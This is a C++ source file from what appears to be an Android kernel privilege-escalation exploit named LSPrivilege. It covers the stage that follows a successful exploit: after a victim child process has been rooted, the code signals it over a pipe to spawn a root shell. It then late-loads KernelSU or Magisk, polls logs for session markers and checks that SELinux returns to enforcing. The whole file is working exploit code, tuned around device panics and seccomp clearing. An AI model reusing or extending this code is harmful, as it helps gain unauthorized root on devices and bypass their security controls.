/*
 * LSPrivilege — root_child frontend procedure (Batch 4, D1=B).
 *
 * The handoff step moved out of ExploitProcedure; the body is unchanged except
 * for using the ExploitSession parameter instead of the procedure's member.
 */

#include "session/root_child_frontend.hpp"

#include "attack/ops.hpp"
#include "route/route_api.hpp"
#include "session/exploit_session.hpp"
#include "session/handoff_probe.hpp"
#include "session/session_markers.h"

#include <sys/wait.h>
#include <unistd.h>

#include <fstream>
#include <iterator>
#include <string>

#include <cerrno>
#include <cstdint>
#include <cstdio>

namespace lsprivilege::session::frontend {
    StageResult RootChildPolicy::run(ExploitSession &session, const VictimChain &chain) {
        return run_root_child_handoff(session, chain);
    }

    /* Stage: settle, root-shell handoff and KernelSU late-load. */
    StageResult run_root_child_handoff(ExploitSession &session, const VictimChain &chain) {
        const int32_t child_alive = chain.child_alive;
        const int32_t seccomp_ok = chain.seccomp_ok;
        const int32_t ever_rooted = chain.ever_rooted;
        /* SESSION-02: the victim protocol pipes and parked handoff state are owned
         * by the session; the child pid is owned by the victim context. */
        victim::VictimContext &pipes = session.victim;
        const pid_t child = pipes.child();
        pid_t &parked_child = session.parked_victim;
        support::UniqueFd &parked_cmd_w = session.parked_victim_cmd;

        /* Let the repaired credential and reclaimed waiter state settle before the
         * rooted child reloads SELinux policy and late-loads KernelSU.  Dispatching
         * immediately regressed the proven 5.15 path: KernelSU loaded, then init
         * exited during policy recovery and the device panicked. */
        usleep(session::g_exploit_session.profile.handoff_pre_dispatch_settle_ms() * 1000U);
        attack::timer_mark("exploit complete");
        if (!ever_rooted) {
            pr_error("w2 never rooted a child\n");
            return StageResult::Failed;
        }
        if (child_alive) {
            errno = 0;
            const ssize_t sent = write(pipes.cmd_write.get(), "G", 1);
            pr_info("handoff: child=%d alive=%d sent=%zd errno=%d\n", child,
                    child_alive, sent, errno);
            if (sent != 1)
                pr_warning("failed to start root shell (child exited early)\n");
            pipes.cmd_write.reset();
            if (!config::runtime_config_snapshot().interactive_shell) {
                /* Non-interactive worker is detached; the victim child exits
                 * immediately after forking it. Reap it here. */
                int32_t child_status = 0;
                while (waitpid(child, &child_status, 0) < 0 && errno == EINTR) {
                }
                pipes.mark_child_exited();
            }
            parked_cmd_w.reset();
        } else if (parked_child > 0) {
            if (write(parked_cmd_w.get(), "G", 1) != 1)
                pr_warning("failed to start root shell (parked child exited)\n");
            parked_cmd_w.reset();
            waitpid(parked_child, nullptr, WNOHANG);
        } else {
            pr_warning("skipping late-load: child died during W3\n");
        }
        pipes.uid_read.reset();

        if (config::runtime_config_snapshot().interactive_shell) {
            /* Keep the native parent alive while the root shell is active:
             * the holder thread's kernel stack carries the fops table until
             * process teardown. The shell script's EXIT trap writes the same
             * per-run tag plus the session-done/enforcing markers. */
            char tag[64];
            snprintf(tag, sizeof(tag), "interactive-root-shell-%d", static_cast<int>(getpid()));
            pr_success("interactive root shell active; exit or disconnect to finish\n");
            /* The rooted victim child waits for the root-shell worker and
             * exits when the shell exits. Waiting on it tracks the real shell
             * lifetime, so a manual `setenforce 1` inside the shell does not
             * make the parent tear down early. */
            if (child > 0) {
                int32_t child_status = 0;
                while (waitpid(child, &child_status, 0) < 0 && errno == EINTR) {
                }
                pipes.mark_child_exited();
            }
            if (config::runtime_config_snapshot().file_logging) {
                const std::string &log_path = config::runtime_config_snapshot().ksu_log_path;
                for (;;) {
                    std::ifstream log(log_path, std::ios::binary);
                    if (log) {
                        const std::string text((std::istreambuf_iterator<char>(log)),
                                               std::istreambuf_iterator<char>());
                        if (text.find(tag) != std::string::npos &&
                            text.find(session::kSessionDoneMarker) != std::string::npos &&
                            text.find(session::kSessionEnforceMarker) != std::string::npos) {
                            break;
                        }
                    }
                    usleep(100000);
                }
            } else {
                /* The shell worker's EXIT trap restores Enforcing before the
                 * worker exits, so this should already be satisfied now that
                 * waitpid() has returned. */
                for (;;) {
                    if (attack::check_selinux_off() == 0) break;
                    usleep(100000);
                }
            }
            pr_success("interactive root shell exited; SELinux restored\n");
            return StageResult::Done;
        }

        /* Magisk owns module activation in the detached session script. Wait
         * for its terminal marker before this process disarms; the KSU probe's
         * wait in the A build was an incidental settle window. A timeout falls
         * back to the original probe, so the worst case equals A. */
        if (config::runtime_config_snapshot().file_logging &&
            config::runtime_config_snapshot().manager_package == "com.topjohnwu.magisk") {
            const std::string &log_path = config::runtime_config_snapshot().ksu_log_path;
            bool settled = false;
            /* Only a marker appended after this invocation may settle C. A
             * reused CLI log otherwise satisfies the wait with a previous
             * run's success. A truncated log resets the boundary. */
            std::streamoff start_offset = 0;
            {
                std::ifstream initial(log_path, std::ios::binary | std::ios::ate);
                if (initial) {
                    const std::streampos end = initial.tellg();
                    if (end > 0) start_offset = static_cast<std::streamoff>(end);
                }
            }
            /* Hold the profile's post-dispatch budget; a marker-only early
             * exit left the root child/disarm race (variant B panicked 3/3).
             * The budget is the generic handoff window, so tuning it never
             * needs a code change. A profile without handoff tuning skips the
             * settle and keeps the probe fallback. */
            const uint64_t settle_ms =
                    session::g_exploit_session.profile.session_settle_ms();
            uint32_t poll_ms =
                    session::g_exploit_session.profile.handoff_module_poll_interval_ms();
            if (settle_ms == 0 || poll_ms == 0) {
                pr_warning("handoff: session settle tuning missing; using the probe\n");
            } else {
                if (poll_ms < 10) poll_ms = 10;
                if (poll_ms > 1000) poll_ms = 1000;
                pr_info("handoff: session settle window=%llums poll=%ums\n",
                        static_cast<unsigned long long>(settle_ms), poll_ms);
                for (uint64_t waited = 0; waited < settle_ms; waited += poll_ms) {
                    if (!settled) {
                        std::ifstream log(log_path, std::ios::binary);
                        if (log) {
                            log.seekg(0, std::ios::end);
                            const std::streampos end = log.tellg();
                            if (static_cast<std::streamoff>(end) < start_offset)
                                start_offset = 0;
                            log.seekg(start_offset);
                            const std::string text((std::istreambuf_iterator<char>(log)),
                                                   std::istreambuf_iterator<char>());
                            if (text.find(session::kSessionDoneMarker) != std::string::npos &&
                                text.find(session::kSessionEnforceMarker) !=
                                        std::string::npos) {
                                settled = true;
                            }
                        }
                    }
                    usleep(static_cast<useconds_t>(poll_ms) * 1000U);
                }
            }
            if (settled) {
                pr_info("handoff: Magisk session settled; KernelSU probe skipped\n");
                return StageResult::Done;
            }
            pr_warning("handoff: Magisk settle marker missing; falling back to the handoff probe\n");
        }

        HandoffPollPolicy handoff_policy;
        handoff_policy.module_poll_attempts =
                session::g_exploit_session.profile.handoff_module_poll_attempts();
        handoff_policy.module_poll_interval_ms =
                session::g_exploit_session.profile.handoff_module_poll_interval_ms();
        handoff_policy.enforce_poll_attempts =
                session::g_exploit_session.profile.handoff_enforce_poll_attempts();
        handoff_policy.enforce_poll_interval_ms =
                session::g_exploit_session.profile.handoff_enforce_poll_interval_ms();
        const std::string empty_log;
        const HandoffProbeResult handoff_result = handoff_probe_run(
                handoff_policy,
                config::runtime_config_snapshot().file_logging
                        ? config::runtime_config_snapshot().ksu_log_path
                        : empty_log);
        if (handoff_result.enforce_ok)
            pr_info("enforce=1 (enforcing)\n");
        else if (handoff_result.ksu_log_loaded)
            pr_warning("enforce=0 (still permissive)\n");
        const int32_t kernelsu_ready = handoff_result.ready() ? 1 : 0;

        /* Fixup: permissive, load_policy, late-load. Module init re-enforces;
         * policy reload keeps it working after enforcing is back. */
        const char *mgr_name = config::runtime_config_snapshot().manager_name();
        if (kernelsu_ready)
            pr_success("%s ready\n", mgr_name);
        else if (handoff_result.ksu_log_failed)
            pr_warning("%s module load failed\n", mgr_name);
        else if (seccomp_ok)
            pr_warning("temporary root ready; %s module load pending\n", mgr_name);
        else
            pr_warning("temporary root ready; %s module not loaded (W3 seccomp clear failed)\n",
                       mgr_name);
        return StageResult::Done;
    }
} // namespace lsprivilege::session::frontend
